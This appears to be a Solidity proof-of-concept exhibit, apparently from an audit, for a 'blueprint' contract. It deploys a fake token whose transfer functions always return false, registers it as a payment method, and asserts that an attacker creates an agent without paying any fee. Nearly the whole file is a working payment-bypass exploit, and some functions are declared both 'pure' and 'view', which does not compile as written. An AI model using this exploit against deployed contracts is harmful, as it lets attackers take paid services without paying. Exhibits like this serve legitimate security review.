// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract FalseToken_9015_L07_r1 {
    function transferFrom(address, address, uint256) external pure returns (bool) { return false; }
    function transfer(address, uint256) external pure returns (bool) { return false; }
    function approve(address, uint256) external pure returns (bool) { return false; }
    function balanceOf(address) external pure view returns (uint256) { return 0; }
    function allowance(address, address) external pure view returns (uint256) { return 0; }
    function totalSupply() external pure view returns (uint256) { return 0; }
}

contract Exploit_9015_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attackerA = address(0xA11CE1);
        address attackerB = address(0xA11CE2);
        _attacker(attackerA);
        _attacker(attackerB);

        FalseToken_9015_L07_r1 ft = new FalseToken_9015_L07_r1();
        blueprint.addPaymentAddress(address(ft));
        blueprint.setCreateAgentTokenCost(address(ft), 100e18);

        vm.prank(attackerA);
        bytes32 pid = blueprint.createProjectID();

        vm.prank(attackerA);
        bytes32 reqId = blueprint.createAgentWithToken(
            pid, "base64Proposal", attackerB, "https://server", address(ft)
        );

        assertTrue(reqId != bytes32(0), "agent not created without payment");
        assertEq(ft.balanceOf(blueprint.feeCollectionWalletAddress()), 0, "fee was transferred");
    }
}
